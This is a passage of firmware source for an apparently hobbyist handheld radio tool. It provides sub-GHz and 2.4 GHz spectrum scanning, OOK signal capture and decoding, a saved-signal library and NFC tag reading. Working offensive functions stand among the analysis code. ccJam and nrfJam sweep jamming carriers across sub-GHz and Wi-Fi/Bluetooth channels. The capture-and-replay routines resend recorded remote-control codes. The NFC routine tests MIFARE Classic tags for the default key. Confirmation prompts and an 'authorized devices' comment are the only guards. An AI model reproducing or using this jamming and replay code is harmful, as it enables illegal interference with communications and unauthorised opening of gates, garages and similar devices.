    uint8_t col[BINS]; int peak = 0; float peakR = -200;
    for (int b = 0; b < BINS; b++) {
      float f = lo + (hi-lo)*b/(BINS-1);
      ccp->setFrequency(f); ccp->startReceive(); delayMicroseconds(900);
      float r = ccp->getRSSI();      // CC1101 RSSI reg is live while in RX
      col[b] = constrain((int)map((int)r,-110,-30,0,100),0,100);
      if (r > peakR) { peakR = r; peak = b; }
    }
    Serial.printf("[cc] %.0f-%.0f peak %.0f dBm\n", lo, hi, peakR);
    for (int b=0;b<BINS;b++) wf[row][b]=col[b];
    row = (row+1) % WF;
    canvas.fillSprite(TFT_BLACK);
    canvas.setTextColor(theme.text); canvas.setTextDatum(TL_DATUM);
    canvas.drawString(String(lo,0)+"-"+String(hi,0)+"M", 2, 2);
    canvas.setTextDatum(TR_DATUM);
    canvas.drawString("pk "+String(lo+(hi-lo)*peak/(BINS-1),2)+" "+String(peakR,0), SCR_W-2, 2);
    for (int b=0;b<BINS;b++) { int h=map(col[b],0,100,0,74); canvas.fillRect(2+b*5, 90-h, 4, h, b==peak?TFT_RED:TFT_ORANGE); }
    for (int r=0;r<WF;r++){ int rr=(row+r)%WF; for(int b=0;b<BINS;b++){ uint8_t v=wf[rr][b]; uint16_t c=canvas.color565(min(255,v*3),v,0); canvas.drawPixel(2+b*5,96+r,c); canvas.drawPixel(3+b*5,96+r,c);} }
    canvas.setTextDatum(TL_DATUM); canvas.drawString("enc=band  back=exit", 2, SCR_H-10);
    canvas.pushSprite(0,0);
    if (backPressed()) break;
  }
}

// CC1101: OOK edge-timing capture (protocol fingerprint)
void ccAnalyze() {
  ccp->setFrequency(433.92); ccp->setOOK(true); ccp->receiveDirect();
  pinMode(PIN_CC_GDO0, INPUT);
  while (true) {
    readEncoder();
    const int MAXE = 300; uint16_t dur[MAXE]; int ne = 0;
    int last = digitalRead(PIN_CC_GDO0); uint32_t t0 = micros(), tl = t0;
    while (micros()-t0 < 250000 && ne < MAXE) {
      int v = digitalRead(PIN_CC_GDO0);
      if (v != last) { uint32_t now = micros(); uint32_t d = now-tl; dur[ne++] = d>65535?65535:d; tl = now; last = v; }
    }
    uint16_t mn = 65535, mx = 0;
    for (int i=0;i<ne;i++){ if(dur[i]>30 && dur[i]<mn) mn=dur[i]; if(dur[i]>mx) mx=dur[i]; }
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(TL_DATUM);
    canvas.drawString("OOK analyze 433.92", 6, 6);
    canvas.drawString("edges: "+String(ne), 6, 28);
    canvas.drawString("short pulse: "+String(ne?mn:0)+"us", 6, 48);
    canvas.drawString("long pulse:  "+String(mx)+"us", 6, 68);
    canvas.setTextColor(ne>24?TFT_GREEN:TFT_DARKGREY);
    canvas.drawString(ne>24?"signal present":"quiet / no OOK", 6, 88);
    int x = 6; for (int i=0;i<ne && x<SCR_W-4;i++){ int w=constrain(dur[i]/60,1,22); canvas.fillRect(x,112,w,8,(i&1)?theme.accent:TFT_DARKGREY); x+=w+1; }
    canvas.setTextColor(theme.text); canvas.drawString("back=exit", 6, SCR_H-12);
    canvas.pushSprite(0,0);
    if (backPressed()) { ccp->setOOK(false); ccp->standby(); break; }
    delay(1);                                          // yield to RTOS
  }
}

// CC1101: transmit jam (carrier) across the selected band
void ccJam() {
  if (!confirmArm("CC1101 JAM")) return;
  ledsAll(leds.Color(90,0,0));
  ccp->setOutputPower(10);                 // key the PA for the jam carrier
  float lo = CC_BANDS[ccBandIdx][0], hi = CC_BANDS[ccBandIdx][1];
  canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(MC_DATUM);
  canvas.setTextColor(TFT_RED);  canvas.drawString("JAMMING", SCR_W/2, 55);
  canvas.setTextColor(theme.text);
  canvas.drawString(String(lo,0)+"-"+String(hi,0)+" MHz hop", SCR_W/2, 85);
  canvas.drawString("back = STOP", SCR_W/2, SCR_H-16);
  canvas.pushSprite(0,0);
  while (true) {
    for (float f=lo; f<=hi; f+=0.5) { ccp->setFrequency(f); ccp->transmitDirect(); delay(2); if (backPressed()) goto done; }
  }
done:
  ccp->standby(); ledsAll(0);
}

// ---- generic OOK capture + replay (test your own / authorized devices) ----
uint16_t rawBuf[512]; int rawLen = 0; float rawFreq = 433.92;
const float RAW_FREQS[] = { 315.0, 433.92, 868.35, 915.0 };
void ccSaveLastCapture();   // defined with the signal-library section below

void ccRecordRaw() {
  int fi = 1; long lp = encoder.getPosition();
  while (true) {
    readEncoder(); long p=encoder.getPosition(); int d=p-lp; lp=p; if (d) fi=(fi+(d>0?1:3))%4;
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.accent); canvas.setTextDatum(TL_DATUM);
    canvas.drawString("Record RAW (OOK)", 6, 6); canvas.setTextColor(theme.text);
    canvas.drawString("freq: "+String(RAW_FREQS[fi],2)+" MHz", 6, 32);
    canvas.drawString("enc=freq  click=listen", 6, 58);
    canvas.drawString("back=exit", 6, SCR_H-12); canvas.pushSprite(0,0);
    if (selPressed()) break;
    if (backPressed()) return;
  }
  rawFreq = RAW_FREQS[fi];
  ccp->setFrequency(rawFreq); ccp->setOOK(true); ccp->receiveDirect(); pinMode(PIN_CC_GDO0, INPUT);
  canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(MC_DATUM);
  canvas.drawString("listening "+String(rawFreq,2)+"MHz", SCR_W/2, SCR_H/2);
  canvas.drawString("press your remote  back=cancel", SCR_W/2, SCR_H/2+20); canvas.pushSprite(0,0);
  uint32_t t0 = millis();
  while (digitalRead(PIN_CC_GDO0)==LOW) {
    if (backPressed()) { ccp->setOOK(false); ccp->standby(); return; }
    if (millis()-t0 > 10000) { ccp->setOOK(false); ccp->standby();
      canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_RED); canvas.setTextDatum(MC_DATUM);
      canvas.drawString("no signal", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0); delay(1200); return; }
  }
  rawLen=0; int level=HIGH; uint32_t tLast=micros();
  while (rawLen < 512) {
    uint32_t edge=micros();
    while (digitalRead(PIN_CC_GDO0)==level) { if (micros()-edge > 20000) goto done; }
    uint32_t now=micros(), dur=now-tLast; rawBuf[rawLen++]=(uint16_t)(dur>65535?65535:dur); tLast=now; level=!level;
  }
done:
  ccp->setOOK(false); ccp->standby();
  canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_GREEN); canvas.setTextDatum(TL_DATUM);
  canvas.drawString("captured "+String(rawLen)+" pulses", 6, 20);
  canvas.setTextColor(theme.text); canvas.drawString(String(rawFreq,2)+" MHz", 6, 44);
  canvas.drawString("click=save to SD   back=exit", 6, SCR_H-12); canvas.pushSprite(0,0);
  logCapture("subghz", "raw "+String(rawLen)+"p @"+String(rawFreq,2));
  while (true){ readEncoder(); if (selPressed()) { ccSaveLastCapture(); break; } if (backPressed()) break; delay(20); }
}

void ccReplayRaw() {
  if (rawLen == 0) { canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_RED); canvas.setTextDatum(MC_DATUM);
    canvas.drawString("record RAW first", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0); delay(1300); return; }
  if (!confirmArm("SUB-GHZ REPLAY")) return;
  ccp->setFrequency(rawFreq); ccp->setOOK(true); ccp->setOutputPower(10); ccp->transmitDirect();
  pinMode(PIN_CC_GDO0, OUTPUT); ledsAll(leds.Color(90,0,0));
  for (int rep=0; rep<3; rep++) {
    int level=HIGH;
    for (int i=0;i<rawLen;i++){ digitalWrite(PIN_CC_GDO0, level); delayMicroseconds(rawBuf[i]); level=!level; }
    digitalWrite(PIN_CC_GDO0, LOW); delay(25);
  }
  ccp->setOOK(false); ccp->standby(); ledsAll(0);
  canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_GREEN); canvas.setTextDatum(MC_DATUM);
  canvas.drawString("replayed x3", SCR_W/2, SCR_H/2-8);
  canvas.setTextColor(theme.text); canvas.drawString(String(rawFreq,2)+" MHz  back=exit", SCR_W/2, SCR_H/2+16);
  canvas.pushSprite(0,0);
  logCapture("subghz", "replay @"+String(rawFreq,2));
  while (true){ readEncoder(); if (backPressed()) break; delay(20); }
}

// ---- SubGHz signal library on SD (/subghz/RAT_<n>.sub) ----
int ccNextSigIdx() {
  int mx = 0; File dir = SD.open("/subghz");
  if (dir) { for (File f = dir.openNextFile(); f; f = dir.openNextFile()) {
    String n = f.name(); int u = n.lastIndexOf('_'), d = n.lastIndexOf('.');
    if (u>=0 && d>u) { int v = n.substring(u+1,d).toInt(); if (v>mx) mx=v; } f.close(); } dir.close(); }
  return mx + 1;
}
void ccSaveLastCapture() {
  canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(MC_DATUM);
  if (!sdReady)    { canvas.setTextColor(TFT_RED); canvas.drawString("no SD card", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0); delay(1300); return; }
  if (rawLen == 0) { canvas.setTextColor(TFT_RED); canvas.drawString("record RAW first", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0); delay(1300); return; }
  SD.mkdir("/subghz");
  String path = "/subghz/RAT_" + String(ccNextSigIdx()) + ".sub";
  File f = SD.open(path, FILE_WRITE);
  if (!f) { canvas.setTextColor(TFT_RED); canvas.drawString("save failed", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0); delay(1300); return; }
  f.printf("freq:%.2f\n", rawFreq);
  f.print("pulses:");
  for (int i=0;i<rawLen;i++){ f.print(rawBuf[i]); f.print(i<rawLen-1 ? ' ' : '\n'); }
  f.close();
  canvas.setTextColor(TFT_GREEN); canvas.drawString("saved", SCR_W/2, SCR_H/2-10);
  canvas.setTextColor(theme.text); canvas.drawString(path, SCR_W/2, SCR_H/2+12); canvas.pushSprite(0,0);
  logCapture("subghz", "saved "+path);
  while (true){ readEncoder(); if (backPressed()) break; delay(20); }
}
bool ccLoadSignal(const String& path) {
  File f = SD.open(path); if (!f) return false;
  rawLen = 0; rawFreq = 433.92;
  while (f.available()) {
    String line = f.readStringUntil('\n');
    if (line.startsWith("freq:")) rawFreq = line.substring(5).toFloat();
    else if (line.startsWith("pulses:")) {
      String p = line.substring(7); int s = 0;
      while (s < (int)p.length() && rawLen < 512) {
        int sp = p.indexOf(' ', s);
        String tok = (sp<0) ? p.substring(s) : p.substring(s, sp);
        tok.trim(); if (tok.length()) rawBuf[rawLen++] = (uint16_t)tok.toInt();
        if (sp<0) break; s = sp+1;
      }
    }
  }
  f.close(); return rawLen > 0;
}
// Reusable Rename/Delete menu for a saved file. primaryLabel is the caller's
// main action. Returns 0 cancel, 1 primary, 2 renamed (path updated), 3 deleted.
int fileActionMenu(String& path, const char* primaryLabel){
  const char* acts[4]={primaryLabel,"Rename","Delete","Cancel"};
  int sel=0; long lp=encoder.getPosition();
  while(true){
    readEncoder(); long p=encoder.getPosition(); int d=p-lp; lp=p; if(d) sel=(sel+(d>0?1:3))%4;
    int sl=path.lastIndexOf('/'); String base=sl>=0?path.substring(sl+1):path;
    canvas.fillSprite(theme.bg); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(theme.accent); canvas.drawString(base.substring(0,26),4,4);
    for(int i=0;i<4;i++){ canvas.setTextColor(i==sel?theme.hi:(i==2?TFT_RED:theme.text)); canvas.drawString((i==sel?"> ":"  ")+String(acts[i]),8,30+i*20); }
    canvas.setTextColor(theme.text); canvas.drawString("click=pick  back=cancel",4,SCR_H-11);
    canvas.pushSprite(0,0); readEncoder();
    if(selPressed()){
      if(sel==0) return 1;
      if(sel==1){ char nn[40]; strncpy(nn,base.c_str(),sizeof(nn)-1); nn[sizeof(nn)-1]=0; textEntry("New name:",nn,40);
        if(strlen(nn)>0){ String np=(sl>=0?path.substring(0,sl+1):String("/"))+String(nn); spiIdleAll(); if(SD.rename(path,np)){ path=np; return 2; } } return 0; }
      if(sel==2){ canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(MC_DATUM); canvas.setTextColor(TFT_RED); canvas.drawString("DELETE?",SCR_W/2,50); canvas.setTextColor(theme.text); canvas.drawString("click=yes  back=no",SCR_W/2,84); canvas.pushSprite(0,0);
        bool yes=false; while(true){ readEncoder(); if(selPressed()){yes=true;break;} if(backPressed())break; delay(20);} if(yes){ spiIdleAll(); SD.remove(path); return 3; } return 0; }
      return 0;
    }
    if(backPressed()) return 0; delay(12);
  }
}
void ccSignalLibrary() {
  if (!sdReady) { canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_RED); canvas.setTextDatum(MC_DATUM);
    canvas.drawString("no SD card", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0); delay(1300); return; }
  rescan:
  { String names[40]; int n = 0;
  File dir = SD.open("/subghz");
  if (dir) { for (File f=dir.openNextFile(); f && n<40; f=dir.openNextFile()){ if(!f.isDirectory()){ String nm=f.name(); int sl=nm.lastIndexOf('/'); names[n++]= sl>=0?nm.substring(sl+1):nm; } f.close(); } dir.close(); }
  if (n == 0) { canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_RED); canvas.setTextDatum(MC_DATUM);
    canvas.drawString("no saved signals", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0); delay(1300); return; }
  int sel=0; long lp=encoder.getPosition();
  while (true) {
    readEncoder(); long p=encoder.getPosition(); int d=p-lp; lp=p;
    if (d) sel=(sel+(d>0?1:n-1))%n;
    canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(theme.accent); canvas.drawString("SIGNAL LIBRARY  "+String(n), 4, 2);
    int top=sel<9?0:sel-8, yy=16;
    for (int i=top;i<n && yy<SCR_H-13;i++){ if(i==sel) canvas.fillRect(2,yy-1,SCR_W-4,13,theme.accent);
      canvas.setTextColor(i==sel?TFT_BLACK:theme.text); canvas.drawString((i==sel?">":" ")+names[i].substring(0,26),4,yy); yy+=13; }
    canvas.setTextColor(theme.text); canvas.drawString("click=menu  back=exit", 4, SCR_H-11);
    canvas.pushSprite(0,0); readEncoder();
    if (selPressed()) {
      String fp="/subghz/"+names[sel]; int a=fileActionMenu(fp,"Load + Replay");
      if (a==1){ if (ccLoadSignal(fp)) ccReplayRaw(); }
      else if (a==2||a==3){ goto rescan; }
      lp=encoder.getPosition();
    }
    if (backPressed()) break;
    delay(12);
  }
  }
}

// Decode a recorded RAW OOK capture into a fixed-code value (PT2262/EV1527
// family), the way RCSwitch does. Rolling codes (KeeLoq etc.) won't decode —
// and we say so rather than pretending.
void ccDecode() {
  canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(TL_DATUM);
  canvas.setTextColor(theme.accent); canvas.drawString("OOK DECODE", 6, 4);
  if (rawLen < 20) {
    canvas.setTextColor(TFT_RED); canvas.drawString("record a RAW signal first", 6, 44); canvas.pushSprite(0,0);
    while (true){ readEncoder(); if (backPressed()) break; delay(20);} return;
  }
  uint32_t te = 65535;                                   // base time = shortest real pulse
  for (int i=0;i<rawLen;i++) if (rawBuf[i]>90 && rawBuf[i]<te) te=rawBuf[i];
  if (te<90 || te>2000) te = 350;
  int start = 0;                                         // anchor after a sync gap
  for (int i=1;i<rawLen;i++) if (rawBuf[i] > te*18) { start=i+1; break; }
  uint32_t code = 0; int bits = 0;
  for (int i=start; i+1<rawLen && bits<32; i+=2) {
    uint32_t h=rawBuf[i], l=rawBuf[i+1];
    if (h > te*18 || l > te*18) break;                   // hit next sync = frame end
    bool hShort = h < te*2, lShort = l < te*2;
    if (!hShort && lShort)      { code=(code<<1)|1; bits++; }   // long/short -> 1
    else if (hShort && !lShort) { code=(code<<1)|0; bits++; }   // short/long -> 0
    else break;
  }
  canvas.setTextColor(theme.text);
  canvas.drawString("freq "+String(rawFreq,2)+"  Te~"+String(te)+"us", 6, 26);
  canvas.drawString("bits: "+String(bits), 6, 46);
  if (bits >= 12) {
    char hx[12]; snprintf(hx,sizeof(hx),"%lX",(unsigned long)code);
    canvas.setTextColor(theme.accent); canvas.drawString("code: 0x"+String(hx), 6, 68);
    String proto = (bits==24)?"PT2262 / EV1527 (24b)":"fixed-code "+String(bits)+"b";
    canvas.setTextColor(TFT_GREEN); canvas.drawString(proto, 6, 90);
    logCapture("subghz","decode 0x"+String(hx)+" "+String(bits)+"b");
  } else {
    canvas.setTextColor(TFT_YELLOW);  canvas.drawString("no fixed-code pattern", 6, 68);
    canvas.setTextColor(TFT_DARKGREY);canvas.drawString("likely rolling / complex", 6, 90);
  }
  canvas.setTextColor(theme.text); canvas.drawString("back=exit", 6, SCR_H-12); canvas.pushSprite(0,0);
  while (true){ readEncoder(); if (backPressed()) break; delay(20);}
}

// Decode one OOK burst on GDO0 (already in OOK receiveDirect) into a bit array.
int ccCaptureBits(uint8_t* bits, int maxbits){
  const int MAXE=500; static uint16_t dur[500]; int ne=0;
  uint32_t t0=micros(), tl=t0; int last=digitalRead(PIN_CC_GDO0);
  while(micros()-t0 < 200000 && ne<MAXE){ int v=digitalRead(PIN_CC_GDO0); if(v!=last){ uint32_t now=micros(); uint32_t d=now-tl; dur[ne++]=d>65535?65535:d; tl=now; last=v; } }
  if(ne<20) return 0;
  uint32_t te=65535; for(int i=0;i<ne;i++) if(dur[i]>90 && dur[i]<te) te=dur[i];
  if(te<90||te>2000) te=350;
  int start=0; for(int i=1;i<ne;i++) if(dur[i]>te*18){ start=i+1; break; }
  int nb=0;
  for(int i=start; i+1<ne && nb<maxbits; i+=2){ uint32_t h=dur[i], l=dur[i+1]; if(h>te*18||l>te*18) break; bool hs=h<te*2, ls=l<te*2; if(!hs&&ls) bits[nb++]=1; else if(hs&&!ls) bits[nb++]=0; else break; }
  return nb;
}
int ccCaptureBitsWait(uint8_t* bits,int maxbits,const char* prompt){
  while(true){
    readEncoder(); if(backPressed()) return 0;
    canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(MC_DATUM); canvas.setTextColor(theme.accent);
    canvas.drawString("ROLLING ANALYZE", SCR_W/2, 40); canvas.setTextColor(theme.text);
    canvas.drawString(prompt, SCR_W/2, 76); canvas.drawString("back=cancel", SCR_W/2, SCR_H-16); canvas.pushSprite(0,0);
    int nb=ccCaptureBits(bits,maxbits);
    if(nb>=12) return nb;
    delay(1);                                          // yield between capture windows
  }
}
// Educational: capture TWO presses, diff the bitstreams -> static ID vs
// changing counter. Teaches rolling-code structure; does NOT jam or replay.
void ccRollingAnalyze(){
  if(!ccReady){ canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_RED); canvas.setTextDatum(MC_DATUM); canvas.drawString("CC1101 not ready",SCR_W/2,SCR_H/2); canvas.pushSprite(0,0); delay(1200); return; }
  ccp->setFrequency(433.92); ccp->setOOK(true); ccp->receiveDirect(); pinMode(PIN_CC_GDO0, INPUT);
  uint8_t b1[80], b2[80];
  int n1=ccCaptureBitsWait(b1,80,"press remote (1 of 2)"); if(n1==0) return;
  int n2=ccCaptureBitsWait(b2,80,"press SAME button (2 of 2)"); if(n2==0) return;
  int m = n1<n2?n1:n2, same=0, changed=0;
  for(int i=0;i<m;i++){ if(b1[i]==b2[i]) same++; else changed++; }
  bool rolling = changed>2;
  while(true){
    readEncoder();
    canvas.fillSprite(theme.bg); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(theme.accent); canvas.drawString("ROLLING ANALYZE", 6, 4);
    canvas.setTextColor(theme.text);
    canvas.drawString("frame: "+String(n1)+"/"+String(n2)+" bits", 6, 24);
    canvas.drawString("static (ID): "+String(same)+" bits", 6, 42);
    canvas.drawString("changed    : "+String(changed)+" bits", 6, 60);
    canvas.setTextColor(rolling?TFT_ORANGE:TFT_GREEN);
    canvas.drawString(rolling?"ROLLING CODE":"FIXED CODE", 6, 82);
    canvas.setTextColor(TFT_DARKGREY);
    canvas.drawString(rolling?"counter changes each press":"same every press (replayable)", 6, 100);
    // bit map: static=dim, changed=accent
    int x=6,y=118; for(int i=0;i<m && x<SCR_W-4;i++){ canvas.fillRect(x,y,3,8,(b1[i]!=b2[i])?theme.accent:TFT_DARKGREY); x+=4; }
    canvas.setTextColor(theme.text); canvas.drawString("back=exit", 6, SCR_H-11); canvas.pushSprite(0,0);
    if(backPressed()) break; delay(20);
  }
  logCapture("subghz","rolling-analyze static="+String(same)+" chg="+String(changed));
}

void runSubGhz() {
  if (!ccReady) { canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_RED); canvas.setTextDatum(MC_DATUM);
    canvas.drawString("CC1101 not ready", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0); delay(1200); screen = SCR_HOME; return; }
  const char* items[] = { "Scan (fixed freqs)", "Spectrum + Waterfall", "Analyze (OOK)", "Record RAW",
                          "Replay RAW (TX)", "Decode (OOK code)", "Rolling analyze (edu)", "Save last capture", "Signal Library", "JAM (TX-danger)" };
  const int N = 10; int idx = 0; long lp = encoder.getPosition();
  while (true) {
    readEncoder();
    long p = encoder.getPosition(); int d = p - lp; lp = p;
    if (d) idx = (idx + (d>0?1:N-1)) % N;
    canvas.fillSprite(theme.bg); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(theme.accent); canvas.drawString("SUB-GHZ / CC1101", 10, 2);
    for (int i=0;i<N;i++){ bool tx = (i==4 || i==9);
      canvas.setTextColor(i==idx?theme.hi:(tx?TFT_RED:theme.text));
      canvas.drawString((i==idx?"> ":"  ")+String(items[i]), 10, 16+i*16); }
    canvas.pushSprite(0,0);
    if (selPressed()) {
      if (idx==0) ccScanFreqs(); else if (idx==1) ccSpectrum(); else if (idx==2) ccAnalyze();
      else if (idx==3) ccRecordRaw(); else if (idx==4) ccReplayRaw(); else if (idx==5) ccDecode();
      else if (idx==6) ccRollingAnalyze(); else if (idx==7) ccSaveLastCapture(); else if (idx==8) ccSignalLibrary(); else ccJam();
      lp = encoder.getPosition();
    }
    if (backPressed()) { screen = SCR_HOME; return; }
  }
}

// ===========================================================================
//  nRF24 2.4GHz  (Stage 1: classic 126-channel carrier scan)
// ===========================================================================
bool nrfReady = false;
void initNrf() {
  spiIdleAll();
  nrfp = new RF24(PIN_NRF_CE, PIN_NRF_CS);
  bool b = nrfp->begin(gbus);
  bool c = b ? nrfp->isChipConnected() : false;
  nrfReady = b && c;
  Serial.printf("[nrf] begin=%d chipConnected=%d ready=%d\n", b, c, nrfReady);
  if (nrfReady) { nrfp->setAutoAck(false); nrfp->disableCRC(); nrfp->startListening(); nrfp->stopListening(); }
}
#define NRF_CH 80   // 2.400-2.479 GHz, 80 channels across the 320px screen

// nRF24: live spectrum bars with cyan peak-hold
void nrfSpectrum() {
  static uint8_t peak[NRF_CH]; for (int i=0;i<NRF_CH;i++) peak[i]=0;
  while (true) {
    readEncoder();
    int hits[NRF_CH] = {0};
    for (int pass=0; pass<40; pass++) for (int c=0;c<NRF_CH;c++){ nrfp->setChannel(c); nrfp->startListening(); delayMicroseconds(130); if (nrfp->testCarrier()) hits[c]++; nrfp->stopListening(); }
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(TL_DATUM);
    canvas.drawString("2.4GHz spectrum", 4, 2);
    for (int c=0;c<NRF_CH;c++){ if (hits[c]>peak[c]) peak[c]=hits[c];
      int h=map(min(hits[c],40),0,40,0,120), ph=map(min((int)peak[c],40),0,40,0,120);
      canvas.fillRect(c*4, SCR_H-14-h, 3, h, hits[c]>25?TFT_RED:TFT_ORANGE);
      canvas.drawFastHLine(c*4, SCR_H-14-ph, 3, TFT_CYAN); }
    canvas.drawString("peak=cyan  back=exit", 4, SCR_H-12);
    canvas.pushSprite(0,0);
    if (backPressed()) break;
  }
}

// nRF24: scrolling waterfall
void nrfWaterfall() {
  const int WF = 58; static uint8_t wf[WF][NRF_CH]; int row = 0;
  while (true) {
    readEncoder();
    for (int c=0;c<NRF_CH;c++){ int h=0; for(int p=0;p<8;p++){ nrfp->setChannel(c); nrfp->startListening(); delayMicroseconds(130); if(nrfp->testCarrier())h++; nrfp->stopListening(); } wf[row][c]=h; }
    row=(row+1)%WF;
    canvas.fillSprite(TFT_BLACK);
    for (int r=0;r<WF;r++){ int rr=(row+r)%WF; for(int c=0;c<NRF_CH;c++){ uint8_t v=wf[rr][c]; uint16_t col=canvas.color565(min(255,v*32),min(255,v*16),0);
      canvas.fillRect(c*4, 8+r*2, 3, 2, col); } }
    canvas.setTextColor(theme.text); canvas.setTextDatum(TL_DATUM); canvas.drawString("2.4G waterfall  back=exit", 4, SCR_H-10);
    canvas.pushSprite(0,0);
    if (backPressed()) break;
  }
}

// nRF24: find the busiest channels and guess the emitter type
void nrfAnalyze() {
  while (true) {
    readEncoder();
    int hits[NRF_CH] = {0};
    for (int pass=0; pass<60; pass++) for (int c=0;c<NRF_CH;c++){ nrfp->setChannel(c); nrfp->startListening(); delayMicroseconds(130); if(nrfp->testCarrier())hits[c]++; nrfp->stopListening(); }
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(TL_DATUM);
    canvas.drawString("2.4GHz analysis", 6, 6);
    int y = 28, shown = 0;
    for (int k=0;k<4;k++){ int best=-1,bv=0; for(int c=0;c<NRF_CH;c++) if(hits[c]>bv){bv=hits[c];best=c;}
      if (best<0 || bv<6) break;
      const char* g = "?";
      if (best==2||best==26||best==80) g="BLE adv"; else if (best<=22) g="WiFi ch1-4"; else if (best<=42) g="WiFi/BT"; else if (best<=62) g="WiFi ch9-11"; else g="BT/other";
      canvas.drawString(String(2400+best)+"MHz ch"+String(best)+"  "+g, 6, y); y+=18; shown++;
      for (int o=-2;o<=2;o++) if (best+o>=0 && best+o<NRF_CH) hits[best+o]=0; }
    if (!shown) canvas.drawString("band quiet", 6, 28);
    canvas.drawString("back=exit", 6, SCR_H-12);
    canvas.pushSprite(0,0);
    if (backPressed()) break;
  }
}

// nRF24: constant-carrier jam swept across the band
void nrfJam() {
  if (!confirmArm("nRF24 JAM")) return;
  ledsAll(leds.Color(90,0,0));
  nrfp->setPALevel(RF24_PA_MAX);
  canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(MC_DATUM);
  canvas.setTextColor(TFT_RED); canvas.drawString("JAMMING 2.4GHz", SCR_W/2, 55);
  canvas.setTextColor(theme.text); canvas.drawString("ch 0-79 sweep", SCR_W/2, 85);
  canvas.drawString("back = STOP", SCR_W/2, SCR_H-16);
  canvas.pushSprite(0,0);
  while (true) {
    for (int c=0;c<NRF_CH;c++){ nrfp->startConstCarrier(RF24_PA_MAX, c); delay(2); if (backPressed()) goto done; }
  }
done:
  nrfp->stopConstCarrier(); nrfp->startListening(); nrfp->stopListening(); ledsAll(0);
}

void runNrf() {
  if (!nrfReady) { canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_RED); canvas.setTextDatum(MC_DATUM);
    canvas.drawString("nRF24 not ready", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0); delay(1200); screen = SCR_HOME; return; }
  const char* items[] = { "Spectrum (bars)", "Waterfall", "Analyze (ID)", "JAM  (TX - danger)" };
  const int N = 4; int idx = 0; long lp = encoder.getPosition();
  while (true) {
    readEncoder();
    long p = encoder.getPosition(); int d = p - lp; lp = p;
    if (d) idx = (idx + (d>0?1:N-1)) % N;
    canvas.fillSprite(theme.bg); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(theme.accent); canvas.drawString("2.4GHz / nRF24", 10, 6);
    for (int i=0;i<N;i++){ canvas.setTextColor(i==idx?theme.hi:(i==3?TFT_RED:theme.text));
      canvas.drawString((i==idx?"> ":"  ")+String(items[i]), 10, 32+i*24); }
    canvas.pushSprite(0,0);
    if (selPressed()) {
      Serial.printf("[nrf] mode %d start\n", idx);
      if (idx==0) nrfSpectrum(); else if (idx==1) nrfWaterfall();
      else if (idx==2) nrfAnalyze(); else nrfJam();
      Serial.printf("[nrf] mode %d end\n", idx);
      lp = encoder.getPosition();
    }
    if (backPressed()) { screen = SCR_HOME; return; }
  }
}

// ===========================================================================
//  PN532 NFC  (Stage 1: read tag UID -> purple radar layer)
//  NOTE: a PN532 reads TAGS, not another reader's field. The Cardputer-Zero
//  "skimmer field detector" idea needs an LF pickup coil / different sensor —
//  flagged for a later hardware add-on; here NFC = tag presence in field.
// ===========================================================================
bool nfcReady = false;
void initNfc() {
  Wire.begin(PIN_I2C_SDA, PIN_I2C_SCL);
  nfc.begin();
  uint32_t v = nfc.getFirmwareVersion();
  nfcReady = (v != 0);
  if (nfcReady) nfc.SAMConfig();
}
extern bool sdReady;    // defined with the Captures/SD section below
String uidHex(uint8_t* uid, uint8_t n) {
  String s = ""; for (int i=0;i<n;i++){ if(uid[i]<16) s+="0"; s+=String(uid[i],HEX)+" "; } s.toUpperCase(); return s;
}
void nfcIdentify(uint8_t* uid, uint8_t ul, char* out) {
  uint8_t key[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
  if (ul==4 && nfc.mifareclassic_AuthenticateBlock(uid, ul, 4, 0, key)) { strcpy(out, "MIFARE Classic *DEFAULT KEY*"); return; }
  uint8_t pg[4];
  if (nfc.mifareultralight_ReadPage(4, pg)) { strcpy(out, "NTAG / Ultralight"); return; }
  if (ul==4) strcpy(out, "MIFARE Classic (keyed)"); else strcpy(out, "ISO14443A");
}

void nfcRead() {
  while (true) {
    readEncoder();
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(TL_DATUM);
    canvas.drawString("NFC read - present tag", 6, 6); canvas.pushSprite(0, 0);
    uint8_t uid[7], ul;
    if (nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A, uid, &ul, 800)) {
      addBlip(L_NFC, -40, false);
      char typ[40]; nfcIdentify(uid, ul, typ);
      bool dflt = (strstr(typ, "DEFAULT") != NULL);
      canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(TL_DATUM);
